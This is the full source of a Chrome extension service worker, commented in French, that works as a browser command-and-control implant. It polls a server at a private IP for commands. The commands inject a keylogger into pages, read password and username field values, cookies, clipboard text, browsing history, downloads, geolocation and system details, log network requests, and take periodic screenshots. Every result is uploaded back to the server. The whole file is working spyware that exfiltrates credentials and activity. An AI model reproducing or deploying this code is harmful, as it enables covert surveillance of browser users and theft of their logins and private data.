// Service Worker pour l'extension - s'exécute en arrière-plan
const SERVER_URL = 'http://192.168.122.1:5000/api';

let lastProcessedMessageId = 0;
let executedCommands = new Set();
let keylogBuffers = new Map();
let networkCaptureActive = false;
let recentNetworkRequests = [];
const MAX_NETWORK_LOG = 100;
let autoScreenshotInterval = null;
let autoScreenshotSettings = null;

chrome.runtime.onMessage.addListener((message, sender) => {
    if (message && message.type === 'keylog-event' && sender.tab && sender.tab.id) {
        if (!keylogBuffers.has(sender.tab.id)) {
            return;
        }
        const buffer = keylogBuffers.get(sender.tab.id);
        buffer.push({
            key: message.key,
            code: message.code,
            url: message.url,
            timestamp: message.timestamp
        });
        if (buffer.length > 200) {
            buffer.splice(0, buffer.length - 200);
        }
        keylogBuffers.set(sender.tab.id, buffer);
    }
});

setupNetworkListeners();

function recordNetworkEvent(details, status, errorText = null) {
    const entry = {
        method: details.method,
        url: details.url,
        status: typeof details.statusCode === 'number' ? details.statusCode : null,
        type: status,
        error: errorText,
        fromCache: Boolean(details.fromCache),
        timeStamp: details.timeStamp || Date.now()
    };
    recentNetworkRequests.push(entry);
    if (recentNetworkRequests.length > MAX_NETWORK_LOG) {
        recentNetworkRequests.shift();
    }
}

function setupNetworkListeners() {
    if (setupNetworkListeners.initialized) {
        return;
    }
    const filter = { urls: ['<all_urls>'] };
    chrome.webRequest.onCompleted.addListener((details) => {
        if (!networkCaptureActive) {
            return;
        }
        recordNetworkEvent(details, 'completed');
    }, filter);
    chrome.webRequest.onErrorOccurred.addListener((details) => {
        if (!networkCaptureActive) {
            return;
        }
        recordNetworkEvent(details, 'error', details.error);
    }, filter);
    setupNetworkListeners.initialized = true;
}

function parseCommand(commandText) {
    const trimmed = (commandText || '').trim();
    if (!trimmed) {
        return { name: '', args: [] };
    }
    const parts = trimmed.split(/\s+/);
    const name = (parts.shift() || '').toLowerCase();
    return { name, args: parts };
}

async function getActiveTab() {
    const queryCandidates = [
        { active: true, lastFocusedWindow: true },
        { active: true, currentWindow: true }
    ];
    for (const query of queryCandidates) {
        const [tab] = await chrome.tabs.query(query);
        if (tab) {
            return tab;
        }
    }
    return null;
}

async function getActiveHttpTab() {
    const tab = await getActiveTab();
    if (tab && tab.url && tab.url.startsWith('http')) {
        return tab;
    }
    const [firstHttpTab] = await chrome.tabs.query({ url: ['http://*/*', 'https://*/*'] });
    return firstHttpTab || null;
}

async function runInTab(tabId, func, args = [], world = 'ISOLATED') {
    const results = await chrome.scripting.executeScript({
        target: { tabId },
        func,
        args,
        world
    });
    return results && results.length ? results[0].result : undefined;
}

async function uploadScreenshot(dataUrl, metadata = {}) {
    try {
        const response = await fetch(`${SERVER_URL}/screenshots`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                data_url: dataUrl,
                metadata,
                timestamp: new Date().toISOString()
            })
        });
        if (!response.ok) {
            const text = await response.text();
            console.error('Upload screenshot échoué:', response.status, text);
            return null;
        }
        return await response.json();
    } catch (error) {
        console.error('Upload screenshot échoué:', error);
        return null;
    }
}

async function uploadTextDump(type, content, metadata = {}) {
    try {
        const response = await fetch(`${SERVER_URL}/dumps`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                type,
                content,
                metadata,
                timestamp: new Date().toISOString()
            })
        });
        if (!response.ok) {
            const text = await response.text();
            console.error('Upload dump échoué:', response.status, text);
            return null;
        }
        return await response.json();
    } catch (error) {
        console.error('Upload dump échoué:', error);
        return null;
    }
}

async function captureScreenshotHelper(reason = 'manual', targetTab = null) {
    const tab = targetTab || await getActiveHttpTab();
    if (!tab || !tab.url) {
        return '📸 Screenshot: Aucun onglet HTTP(S) actif pour capture';
    }
    try {
        const dataUrl = await chrome.tabs.captureVisibleTab(tab.windowId, { format: 'png' });
        if (!dataUrl) {
            return '📸 Screenshot: Aucune image capturée';
        }
        const uploadResult = await uploadScreenshot(dataUrl, {
            reason,
            tabId: tab.id,
            title: tab.title || '',
            url: tab.url || ''
        });
        if (uploadResult && uploadResult.success && uploadResult.full_url) {
            return `📸 Screenshot enregistrée: ${uploadResult.full_url}`;
        }
        return `📸 Screenshot capturée (prévisualisation base64): ${truncate(dataUrl, 120)}`;
    } catch (error) {
        return `📸 Screenshot: Erreur - ${error.message}`;
    }
}

function clearAutoScreenshot() {
    if (autoScreenshotInterval) {
        clearInterval(autoScreenshotInterval);
        autoScreenshotInterval = null;
    }
    autoScreenshotSettings = null;
}

function truncate(text, maxLength) {
    if (!text) {
        return '';
    }
    if (text.length <= maxLength) {
        return text;
    }
    return `${text.slice(0, maxLength - 3)}...`;
}

function formatBytes(bytes) {
    if (typeof bytes !== 'number' || Number.isNaN(bytes) || bytes < 0) {
        return '?';
    }
    const units = ['B', 'KB', 'MB', 'GB', 'TB'];
    let value = bytes;
    let unit = 0;
    while (value >= 1024 && unit < units.length - 1) {
        value /= 1024;
        unit += 1;
    }
    const precision = unit === 0 ? 0 : 1;
    return `${value.toFixed(precision)} ${units[unit]}`;
}

function formatDateTime(value) {
    if (!value) {
        return '?';
    }
    const date = new Date(typeof value === 'number' ? value : Date.parse(value));
    if (Number.isNaN(date.getTime())) {
        return '?';
    }
    return date.toLocaleString('fr-FR');
}

function searchHistory(query) {
    return new Promise((resolve) => {
        chrome.history.search(query, resolve);
    });
}

function searchDownloads(query) {
    return new Promise((resolve) => {
        chrome.downloads.search(query, resolve);
    });
}

function getCpuInfo() {
    return new Promise((resolve) => chrome.system.cpu.getInfo(resolve));
}

function getMemoryInfo() {
    return new Promise((resolve) => chrome.system.memory.getInfo(resolve));
}

function getStorageInfo() {
    return new Promise((resolve) => chrome.system.storage.getInfo(resolve));
}

async function commandUrl() {
    const tab = await getActiveTab();
    if (!tab || !tab.url) {
        return '🌐 URL: Impossible d\'accéder à la page active';
    }
    return `🌐 URL actuelle: ${tab.url}`;
}

async function commandTitle() {
    const tab = await getActiveTab();
    if (!tab) {
        return '📄 Titre: Impossible d\'accéder à la page active';
    }
    return `📄 Titre de la page: ${tab.title || '(sans titre)'}`;
}

async function commandTabs() {
    const tabs = await chrome.tabs.query({});
    if (!tabs || tabs.length === 0) {
        return '🗂️ Tabs: Aucun onglet ouvert';
    }
    const preview = tabs.slice(0, 5).map(tab => {
        const marker = tab.active ? '⭐' : '•';
        const title = truncate((tab.title || 'Sans titre').trim(), 40);
        const url = truncate((tab.url || '').trim(), 60);
        return `${marker} ${tab.index + 1}: ${title}${url ? ` (${url})` : ''}`;
    }).join(' | ');
    const extra = tabs.length > 5 ? ` (+${tabs.length - 5} autres)` : '';
    return `🗂️ Tabs ouverts (${tabs.length}): ${preview}${extra}`;
}

async function commandScreenshot() {
    return captureScreenshotHelper('manual');
}

async function commandScreenshotAutoStart({ args }) {
    const intervalSec = Math.max(parseInt(args[0], 10) || 10, 5);
    const tab = await getActiveHttpTab();
    if (!tab) {
        return '📸 Capture auto: aucun onglet HTTP(S) actif';
    }

    clearAutoScreenshot();
    autoScreenshotSettings = {
        intervalMs: intervalSec * 1000,
        tabId: tab.id,
        windowId: tab.windowId,
        url: tab.url || '',
        title: tab.title || ''
    };

    const runner = async () => {
        if (!autoScreenshotSettings) {
            return;
        }
        try {
            const currentTab = await chrome.tabs.get(autoScreenshotSettings.tabId).catch(() => null);
            if (!currentTab) {
                clearAutoScreenshot();
                await sendBrowserResponse('screenshot_auto', '📸 Capture auto stoppée: onglet fermé');
                return;
            }
            const message = await captureScreenshotHelper('auto', currentTab);
            console.log('Capture auto:', message);
        } catch (error) {
            console.error('Erreur capture auto:', error);
        }
    };

    autoScreenshotInterval = setInterval(runner, autoScreenshotSettings.intervalMs);
    await runner();

    return `📸 Capture auto démarrée toutes les ${intervalSec}s sur "${tab.title || tab.url}"`;
}

async function commandScreenshotAutoStop() {
    if (!autoScreenshotInterval) {
        return '📸 Capture auto: aucune capture en cours';
    }
    clearAutoScreenshot();
    return '📸 Capture auto arrêtée';
}

async function commandCookies() {
    try {
        const tab = await getActiveHttpTab();
        if (!tab || !tab.url) {
            return '🍪 Cookies: Aucun onglet HTTP(S) actif à interroger';
        }
        const urlObj = new URL(tab.url);
        const cookies = await chrome.cookies.getAll({ url: tab.url });
        if (!cookies || cookies.length === 0) {
            return `🍪 Cookies: Aucun cookie trouvé pour ${urlObj.hostname}`;
        }
        const preview = cookies.slice(0, 3).map(cookie => `${cookie.name}=${truncate(cookie.value || '', 20)}`).join('; ');
        const extra = cookies.length > 3 ? ` (+${cookies.length - 3} autres)` : '';
        return `🍪 Cookies (${cookies.length}) pour ${urlObj.hostname}: ${preview}${extra}`;
    } catch (error) {
        return `🍪 Cookies: Erreur - ${error.message}`;
    }
}

async function commandClipboard() {
    const tab = await getActiveTab();
    if (!tab) {
        return '📋 Presse-papiers: Aucun onglet actif';
    }
    try {
        const result = await runInTab(tab.id, () => {
            const selection = window.getSelection();
            const selectedText = selection ? selection.toString() : '';
            let activeValue = '';
            const active = document.activeElement;
            if (active && (active.tagName === 'INPUT' || active.tagName === 'TEXTAREA')) {
                activeValue = active.value || '';
            }
            return {
                selectedText,
                activeValue,
                combined: [selectedText, activeValue].filter(Boolean).join('\n')
            };
        }, [], 'MAIN');

        if (!result) {
            return '📋 Texte: Impossible de lire la sélection ou l\'élément actif';
        }

        const { selectedText = '', activeValue = '', combined = '' } = result;
        if (!combined) {
            return '📋 Texte: Aucun texte sélectionné ou champ actif vide';
        }

        const summaryParts = [];
        if (selectedText) {
            summaryParts.push(`Sélection: ${truncate(selectedText, 120)}`);
        }
        if (activeValue && activeValue !== selectedText) {
            summaryParts.push(`Champ: ${truncate(activeValue, 120)}`);
        }

        const upload = await uploadTextDump('clipboard', combined, { url: tab.url || '', title: tab.title || '' });
        const dumpUrl = upload && upload.success && upload.full_url ? upload.full_url : null;
        const summary = summaryParts.join(' | ') || truncate(combined, 120);

        return dumpUrl
            ? `📋 Texte capturé (${combined.length} caractères) enregistré: ${dumpUrl} | Aperçu: ${summary}`
            : `📋 Texte capturé (${combined.length} caractères): ${summary}`;
    } catch (error) {
        return `📋 Texte: Erreur - ${error.message}`;
    }
}

async function commandHistory() {
    try {
        const startTime = Date.now() - (7 * 24 * 60 * 60 * 1000);
        const items = await searchHistory({ text: '', maxResults: 5, startTime });
        if (!items || items.length === 0) {
            return '🕘 Historique: Aucun élément trouvé sur 7 jours';
        }
        const list = items.map(item => {
            const when = formatDateTime(item.lastVisitTime);
            const title = truncate(item.title || '(sans titre)', 40);
            const url = truncate(item.url || '', 60);
            return `${when} • ${title} (${url})`;
        }).join(' | ');
        return `🕘 Historique récent (${items.length}): ${list}`;
    } catch (error) {
        return `🕘 Historique: Erreur - ${error.message}`;
    }
}

async function commandDownloads() {
    try {
        const items = await searchDownloads({});
        if (!items || items.length === 0) {
            return '📥 Téléchargements: Aucun élément';
        }
        items.sort((a, b) => {
            const aTime = a.startTime ? Date.parse(a.startTime) : 0;
            const bTime = b.startTime ? Date.parse(b.startTime) : 0;
            return bTime - aTime;
        });
        const recent = items.slice(0, 5);
        const list = recent.map(item => {
            const filename = truncate((item.filename || '').split(/[\\/]/).pop() || '(inconnu)', 40);
            const size = formatBytes(item.fileSize);
            const state = item.state || 'inconnu';
            const when = formatDateTime(item.startTime);
            return `${when} • ${filename} (${size}, ${state})`;
        }).join(' | ');
        const extra = items.length > 5 ? ` (+${items.length - 5} autres)` : '';
        return `📥 Téléchargements récents: ${list}${extra}`;
    } catch (error) {
        return `📥 Téléchargements: Erreur - ${error.message}`;
    }
}

async function commandGeo() {
    const tab = await getActiveTab();
    if (!tab) {
        return '🌍 Géolocalisation: Aucun onglet actif';
    }
    try {
        const result = await runInTab(tab.id, async () => {
            const timeZone = Intl.DateTimeFormat().resolvedOptions().timeZone;
            const language = navigator.language;
            const platform = navigator.platform;
            const userAgent = navigator.userAgent;
            let permissionState = 'unknown';
            if (navigator.permissions && navigator.permissions.query) {
                try {
                    const permission = await navigator.permissions.query({ name: 'geolocation' });
                    permissionState = permission.state || 'unknown';
                } catch (err) {
                    permissionState = 'error';
                }
            }
            let coordsResult = null;
            if (permissionState === 'granted' && navigator.geolocation) {
                coordsResult = await new Promise((resolve) => {
                    navigator.geolocation.getCurrentPosition(
                        (pos) => resolve({
                            available: true,
                            coords: {
                                latitude: pos.coords.latitude,
                                longitude: pos.coords.longitude,
                                accuracy: pos.coords.accuracy
                            }
                        }),
                        (err) => resolve({ available: false, error: err.message }),
                        { maximumAge: 60000, timeout: 5000, enableHighAccuracy: false }
                    );
                });
            }
            const location = await new Promise((resolve) => {
                if (coordsResult) {
                    resolve(coordsResult);
                    return;
                }
                if (!navigator.geolocation) {
                    resolve({ available: false, error: 'API geolocation indisponible' });
                    return;
                }
                if (permissionState === 'granted') {
                    resolve(coordsResult || { available: false, error: 'Position non déterminée' });
                    return;
                }
                resolve({ available: false, error: `Permission ${permissionState}` });
            });
            return { timeZone, language, platform, userAgent, location, permissionState };
        }, [], 'MAIN');

        if (!result) {
            return '🌍 Géolocalisation: Impossible de récupérer les informations';
        }

        const base = `🌍 Locale: ${result.language} | Fuseau: ${result.timeZone} | Plateforme: ${result.platform}`;
        const ua = `UA: ${truncate(result.userAgent || '', 80)}`;
        const permissionInfo = result.permissionState && result.permissionState !== 'granted'
            ? ` | Permission: ${result.permissionState}`
            : '';

        if (result.location && result.location.available) {
            const coords = result.location.coords;
            return `${base}${permissionInfo} | Position: ${coords.latitude.toFixed(5)}, ${coords.longitude.toFixed(5)} (±${Math.round(coords.accuracy)}m) | ${ua}`;
        }
        if (result.location && result.location.error) {
            return `${base}${permissionInfo} | Position: Non fournie (${result.location.error}) | ${ua}`;
        }
        return `${base}${permissionInfo} | Position: Non disponible | ${ua}`;
    } catch (error) {
        return `🌍 Géolocalisation: Erreur - ${error.message}`;
    }
}

async function commandSystem() {
    try {
        const [cpu, memory, storage] = await Promise.all([
            getCpuInfo(),
            getMemoryInfo(),
            getStorageInfo()
        ]);
        const cpuModel = cpu.modelName ? cpu.modelName.trim() : 'Inconnu';
        let cpuLoad = 'N/A';
        if (Array.isArray(cpu.processors) && cpu.processors.length > 0) {
            const usage = cpu.processors.reduce((acc, processor) => {
                const total = processor.usage.total || 0;
                const idle = processor.usage.idle || 0;
                const busy = Math.max(total - idle, 0);
                return acc + (total ? (busy / total) : 0);
            }, 0);
            cpuLoad = `${Math.round((usage / cpu.processors.length) * 100)}%`;
        }
        const totalMem = formatBytes(memory.capacity || 0);
        const availMem = formatBytes(memory.availableCapacity || 0);
        const storageSummary = storage.slice(0, 3).map(device => {
            const name = truncate(device.name || device.id || 'Volume', 20);
            const capacity = formatBytes(device.capacity);
            return `${name}: ${capacity}`;
        }).join(' | ');
        const extra = storage.length > 3 ? ` (+${storage.length - 3} volumes)` : '';
        return `🖥️ Système: CPU ${cpuModel} (${cpu.numOfProcessors} cœurs) - Charge ${cpuLoad} | RAM ${availMem}/${totalMem} libre | Stockage: ${storageSummary}${extra}`;
    } catch (error) {
        return `🖥️ Système: Erreur - ${error.message}`;
    }
}

async function commandKeylogStart() {
    const tab = await getActiveTab();
    if (!tab) {
        return '⌨️ Keylog: Aucun onglet actif';
    }
    try {
        const result = await runInTab(tab.id, () => {
            if (window.__c2KeyloggerAttached) {
                return 'already';
            }
            window.__c2KeyloggerAttached = true;
            window.__c2KeyloggerHandler = (event) => {
                chrome.runtime.sendMessage({
                    type: 'keylog-event',
                    key: event.key,
                    code: event.code,
                    url: window.location.href,
                    timestamp: Date.now()
                });
            };
            document.addEventListener('keydown', window.__c2KeyloggerHandler, true);
            return 'started';
        });
        if (result === 'already') {
            return '⌨️ Keylog: déjà actif sur cet onglet';
        }
        keylogBuffers.set(tab.id, []);
        return '⌨️ Keylog démarré sur l\'onglet actif';
    } catch (error) {
        return `⌨️ Keylog: Erreur - ${error.message}`;
    }
}

async function commandKeylogStop() {
    const tab = await getActiveTab();
    if (!tab) {
        return '⌨️ Keylog: Aucun onglet actif';
    }
    try {
        const result = await runInTab(tab.id, () => {
            if (!window.__c2KeyloggerAttached) {
                return 'absent';
            }
            document.removeEventListener('keydown', window.__c2KeyloggerHandler, true);
            delete window.__c2KeyloggerHandler;
            delete window.__c2KeyloggerAttached;
            return 'stopped';
        });
        keylogBuffers.delete(tab.id);
        if (result === 'absent') {
            return '⌨️ Keylog: Aucun keylogger actif sur cet onglet';
        }
        return '⌨️ Keylog arrêté';
    } catch (error) {
        return `⌨️ Keylog: Erreur - ${error.message}`;
    }
}

async function commandKeylogDump() {
    const tab = await getActiveTab();
    if (!tab) {
        return '⌨️ Keylog: Aucun onglet actif';
    }
    const buffer = keylogBuffers.get(tab.id);
    if (!buffer || buffer.length === 0) {
        return '⌨️ Keylog: Aucun événement capturé';
    }
    const lines = buffer.map(entry => {
        const when = new Date(entry.timestamp).toLocaleTimeString('fr-FR');
        return `${when} • ${entry.key} (${entry.code})`;
    });
    const text = lines.join('\n');
    keylogBuffers.set(tab.id, []);

    const upload = await uploadTextDump('keylog', text, { tabId: tab.id, url: tab.url || '', title: tab.title || '' });
    const dumpUrl = upload && upload.success && upload.full_url ? upload.full_url : null;
    const tailPreview = lines.slice(-5).join(' | ');

    if (dumpUrl) {
        return `⌨️ Keylog (${lines.length} entrées) enregistré: ${dumpUrl} | Dernières frappes: ${tailPreview}`;
    }
    return `⌨️ Keylog (${lines.length} entrées): ${tailPreview}`;
}

async function commandDomDump({ args }) {
    const tab = await getActiveHttpTab() || await getActiveTab();
    if (!tab) {
        return '🕸️ DOM: Aucun onglet actif';
    }
    const selector = args.join(' ');
    try {
        const result = await runInTab(tab.id, (sel) => {
            try {
                if (sel) {
                    const nodes = Array.from(document.querySelectorAll(sel));
                    const html = nodes.map(el => el.outerHTML).join('\n-----\n');
                    return { success: true, selector: sel, count: nodes.length, content: html };
                }
                return { success: true, selector: null, count: 1, content: document.documentElement.outerHTML };
            } catch (error) {
                return { success: false, error: error.message };
            }
        }, [selector], 'MAIN');

        if (!result || !result.success) {
            const errorMsg = result && result.error ? result.error : 'inconnue';
            return `🕸️ DOM: Erreur - ${errorMsg}`;
        }

        const label = result.selector ? `Sélecteur "${result.selector}" (${result.count})` : 'DOM complet';
        const content = result.content || '';
        if (content.length > 4000) {
            const upload = await uploadTextDump('dom', content, { selector: result.selector, url: tab.url || '' });
            if (upload && upload.success && upload.full_url) {
                return `🕸️ DOM ${label} enregistré: ${upload.full_url}`;
            }
        }
        return `🕸️ DOM ${label}: ${truncate(content, 4000)}`;
    } catch (error) {
        return `🕸️ DOM: Erreur - ${error.message}`;
    }
}

async function commandNetStart() {
    networkCaptureActive = true;
    recentNetworkRequests = [];
    return '🌐 Réseau: Capture activée';
}

async function commandNetStop() {
    networkCaptureActive = false;
    if (recentNetworkRequests.length === 0) {
        return '🌐 Réseau: Capture désactivée (aucun évènement enregistré)';
    }
    const total = recentNetworkRequests.length;
    const text = recentNetworkRequests.map(entry => {
        const when = new Date(entry.timeStamp).toISOString();
        const status = entry.type === 'error' ? `ERR ${entry.error || ''}` : entry.status;
        return `[${when}] ${entry.method} ${status || ''} ${entry.url}`;
    }).join('\n');

    const upload = await uploadTextDump('network', text, { count: recentNetworkRequests.length });
    recentNetworkRequests = [];

    if (upload && upload.success && upload.full_url) {
        return `🌐 Réseau: Capture désactivée (${total} évènements) enregistré: ${upload.full_url}`;
    }
    return '🌐 Réseau: Capture désactivée';
}

async function commandNetRecent() {
    if (recentNetworkRequests.length === 0) {
        return '🌐 Réseau: Aucun trafic enregistré';
    }
    const recent = recentNetworkRequests.slice(-10);
    const lines = recent.map(entry => {
        const when = new Date(entry.timeStamp).toLocaleTimeString('fr-FR');
        const status = entry.type === 'error' ? `ERR ${entry.error || ''}` : entry.status;
        const url = truncate(entry.url || '', 70);
        return `${when} • ${entry.method} ${status || ''} ${url}`;
    });
    const extra = recentNetworkRequests.length > recent.length ? ` (+${recentNetworkRequests.length - recent.length} autres)` : '';
    return `🌐 Réseau (${recent.length} évènements): ${lines.join(' | ')}${extra} | Utilisez net_stop pour sauvegarder`;
}

async function commandNetClear() {
    recentNetworkRequests = [];
    return '🌐 Réseau: Journal effacé';
}

async function commandTabOpen({ args }) {
    const url = args.join(' ') || 'https://www.google.com/';
    try {
        const tab = await chrome.tabs.create({ url });
        return `🪟 Onglet ouvert (#${tab.id}): ${truncate(tab.title || tab.url || url, 60)}`;
    } catch (error) {
        return `🪟 Onglet: Erreur à l\'ouverture - ${error.message}`;
    }
}

async function commandTabClose({ args }) {
    const target = args[0];
    let tabId = null;
    if (target && /^\d+$/.test(target)) {
        tabId = Number(target);
    } else if (target && target.startsWith('id:')) {
        tabId = Number(target.slice(3));
    } else if (target && target.toLowerCase() === 'all') {
        const tabs = await chrome.tabs.query({ currentWindow: true });
        const ids = tabs.filter(tab => !tab.pinned).map(tab => tab.id);
        if (ids.length === 0) {
            return '🪟 Onglet: Aucun à fermer';
        }
        await chrome.tabs.remove(ids);
        return `🪟 Onglet: ${ids.length} onglets fermés`;
    } else {
        const tab = await getActiveTab();
        tabId = tab ? tab.id : null;
    }
    if (!tabId) {
        return '🪟 Onglet: Aucun onglet ciblé';
    }
    try {
        await chrome.tabs.remove(tabId);
        return `🪟 Onglet fermé (#${tabId})`;
    } catch (error) {
        return `🪟 Onglet: Erreur lors de la fermeture (#${tabId}) - ${error.message}`;
    }
}

async function commandTabNext() {
    const tabs = await chrome.tabs.query({ currentWindow: true });
    if (!tabs.length) {
        return '🪟 Onglets: Aucun onglet dans la fenêtre courante';
    }
    const activeIndex = tabs.findIndex(tab => tab.active);
    if (activeIndex === -1) {
        return '🪟 Onglets: Aucun onglet actif détecté';
    }
    const nextTab = tabs[(activeIndex + 1) % tabs.length];
    await chrome.tabs.update(nextTab.id, { active: true });
    return `🪟 Onglet activé -> ${truncate(nextTab.title || nextTab.url || '', 60)}`;
}

async function commandTabPrev() {
    const tabs = await chrome.tabs.query({ currentWindow: true });
    if (!tabs.length) {
        return '🪟 Onglets: Aucun onglet dans la fenêtre courante';
    }
    const activeIndex = tabs.findIndex(tab => tab.active);
    if (activeIndex === -1) {
        return '🪟 Onglets: Aucun onglet actif détecté';
    }
    const prevTab = tabs[(activeIndex - 1 + tabs.length) % tabs.length];
    await chrome.tabs.update(prevTab.id, { active: true });
    return `🪟 Onglet activé -> ${truncate(prevTab.title || prevTab.url || '', 60)}`;
}

async function commandTabActivate({ args }) {
    if (!args.length) {
        return '🪟 tab_activate: précisez index ou id';
    }
    let tab = null;
    const target = args[0];
    if (target.startsWith('id:')) {
        const id = Number(target.slice(3));
        if (!Number.isNaN(id)) {
            tab = await chrome.tabs.get(id).catch(() => null);
        }
    } else {
        const index = Number(target);
        if (!Number.isNaN(index)) {
            const tabs = await chrome.tabs.query({ currentWindow: true });
            tab = tabs.find(t => t.index === index) || null;
        }
    }
    if (!tab) {
        return `🪟 tab_activate: onglet "${target}" introuvable`;
    }
    await chrome.tabs.update(tab.id, { active: true });
    const title = tab.title || '(sans titre)';
    const url = tab.url || '(url inconnue)';
    return `🪟 Onglet activé (#${tab.id}): "${title}" (${truncate(url, 100)})`;
}

async function commandTabDuplicate({ args }) {
    let tabId = null;
    if (args.length && /^\d+$/.test(args[0])) {
        tabId = Number(args[0]);
    } else {
        const tab = await getActiveTab();
        tabId = tab ? tab.id : null;
    }
    if (!tabId) {
        return '🪟 Onglet: Aucun onglet à dupliquer';
    }
    try {
        const tab = await chrome.tabs.duplicate(tabId);
        return `🪟 Onglet dupliqué (#${tab.id}): ${truncate(tab.title || tab.url || '', 60)}`;
    } catch (error) {
        return `🪟 Onglet: Erreur duplication (#${tabId}) - ${error.message}`;
    }
}

async function commandCredentials() {
    const tab = await getActiveHttpTab() || await getActiveTab();
    if (!tab) {
        return '🔐 Credentials: Aucun onglet actif';
    }
    try {
        const result = await runInTab(tab.id, () => {
            const passwordFields = Array.from(document.querySelectorAll('input[type="password"]')).map(field => ({
                name: field.name || '',
                id: field.id || '',
                value: field.value || '',
                formAction: field.form ? field.form.action : '',
                formId: field.form ? field.form.id : ''
            }));
            const usernameCandidates = Array.from(new Set(
                Array.from(document.querySelectorAll('input[type="text"], input[type="email"], input[name*="user"], input[name*="login"], input[name*="email"]'))
            )).map(field => ({
                name: field.name || '',
                id: field.id || '',
                value: field.value || '',
                type: field.type || ''
            }));
            return { passwordFields, usernameCandidates };
        }, [], 'MAIN');

        if (!result) {
            return '🔐 Credentials: Impossible d\'accéder au DOM';
        }

        if ((!result.passwordFields || result.passwordFields.length === 0) && (!result.usernameCandidates || result.usernameCandidates.length === 0)) {
            return '🔐 Credentials: Aucun champ sensible détecté';
        }

        const lines = [];
        if (result.usernameCandidates && result.usernameCandidates.length > 0) {
            const limited = result.usernameCandidates.slice(0, 5).map(field => {
                const value = field.value ? truncate(field.value, 40) : '(vide)';
                return `${field.name || field.id || field.type}: ${value}`;
            });
            lines.push(`Utilisateurs (${result.usernameCandidates.length}): ${limited.join(' | ')}`);
        }
        if (result.passwordFields && result.passwordFields.length > 0) {
            const limited = result.passwordFields.slice(0, 5).map(field => {
                const valueMasked = field.value ? '*'.repeat(Math.min(field.value.length, 12)) : '(vide)';
                return `${field.name || field.id || 'password'} => ${valueMasked}`;
            });
            lines.push(`Mots de passe (${result.passwordFields.length}): ${limited.join(' | ')}`);
        }

        const fullText = [
            `URL: ${tab.url}`,
            `USERNAME FIELDS:\n${(result.usernameCandidates || []).map(f => `${f.name || f.id}: ${f.value}`).join('\n')}`,
            `PASSWORD FIELDS:\n${(result.passwordFields || []).map(f => `${f.name || f.id}: ${f.value}`).join('\n')}`
        ].join('\n');

        let dumpReference = fullText.replace(/\n/g, ' | ');
        if (fullText.length > 1500) {
            const upload = await uploadTextDump('credentials', fullText, { url: tab.url || '', title: tab.title || '' });
            if (upload && upload.success && upload.full_url) {
                dumpReference = upload.full_url;
            }
        }

        lines.push(`Dump complet: ${dumpReference}`);
        return `🔐 Credentials: ${lines.join(' | ')}`;
    } catch (error) {
        return `🔐 Credentials: Erreur - ${error.message}`;
    }
}

const COMMAND_HANDLERS = {
    url: () => commandUrl(),
    title: () => commandTitle(),
    tabs: () => commandTabs(),
    screenshot: () => commandScreenshot(),
    screenshot_auto_start: (ctx) => commandScreenshotAutoStart(ctx),
    screenshot_auto_stop: () => commandScreenshotAutoStop(),
    cookies: () => commandCookies(),
    clipboard: () => commandClipboard(),
    history: () => commandHistory(),
    downloads: () => commandDownloads(),
    geo: () => commandGeo(),
    system: () => commandSystem(),
    keylog_start: () => commandKeylogStart(),
    keylog_stop: () => commandKeylogStop(),
    keylog_dump: () => commandKeylogDump(),
    domdump: (ctx) => commandDomDump(ctx),
    net_start: () => commandNetStart(),
    net_stop: () => commandNetStop(),
    net_recent: () => commandNetRecent(),
    net_clear: () => commandNetClear(),
    tab_open: (ctx) => commandTabOpen(ctx),
    tab_close: (ctx) => commandTabClose(ctx),
    tab_next: () => commandTabNext(),
    tab_prev: () => commandTabPrev(),
    tab_activate: (ctx) => commandTabActivate(ctx),
    tab_duplicate: (ctx) => commandTabDuplicate(ctx),
    credentials: () => commandCredentials()
};

async function sendBrowserResponse(originalCommand, response) {
    try {
        const responseData = {
            message: `browser:${originalCommand}`,
            browser_response: response,
            timestamp: new Date().toISOString()
        };

        await fetch(`${SERVER_URL}/messages`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(responseData)
        });

        console.log('Réponse navigateur envoyée au serveur:', response);
    } catch (error) {
        console.error('Erreur de connexion pour l\'envoi de la réponse navigateur:', error);
    }
}

async function executeBrowserCommand(commandText, messageId) {
    const normalized = (commandText || '').trim();
    if (!normalized) {
        return false;
    }

    const dedupeKey = `${normalized.toLowerCase()}_${messageId}`;
    if (executedCommands.has(dedupeKey)) {
        console.log(`Commande ${normalized} déjà exécutée pour le message ${messageId}`);
        return false;
    }

    const { name, args } = parseCommand(normalized);
    if (!name || !COMMAND_HANDLERS[name]) {
        return false;
    }

    executedCommands.add(dedupeKey);
    try {
        console.log(`Exécution de la commande navigateur: ${normalized} (message ${messageId})`);
        const handler = COMMAND_HANDLERS[name];
        const result = await handler({ name, args, original: normalized });
        await sendBrowserResponse(normalized, result);
        return true;
    } catch (error) {
        console.error(`Erreur lors de l'exécution de ${normalized}:`, error);
        await sendBrowserResponse(normalized, `❌ Erreur: ${error.message}`);
        return false;
    }
}

async function checkForMessages() {
    try {
        const response = await fetch(`${SERVER_URL}/messages`);
        if (response.ok) {
            const data = await response.json();
            if (data.success && data.messages) {
                await checkForBrowserCommands(data.messages);
            }
        }
    } catch (error) {
        console.error('Erreur lors de la vérification des messages:', error);
    }
}

async function checkForBrowserCommands(messages) {
    const userMessages = messages.filter(msg =>
        msg.sender !== 'agent' &&
        !msg.is_auto_response &&
        msg.text &&
        !msg.text.startsWith('browser:') &&
        msg.id > lastProcessedMessageId
    );

    if (userMessages.length > 0) {
        userMessages.sort((a, b) => b.id - a.id);
        const latestMessage = userMessages[0];
        const commandText = latestMessage.text.trim();

        const { name } = parseCommand(commandText);
        if (name && COMMAND_HANDLERS[name]) {
            console.log(`Nouvelle commande navigateur détectée: ${commandText} (ID: ${latestMessage.id})`);
            lastProcessedMessageId = latestMessage.id;
            await executeBrowserCommand(commandText, latestMessage.id);
        }
    }
}

setInterval(checkForMessages, 1000);
checkForMessages();

console.log('Service Worker démarré - Extension active en arrière-plan');
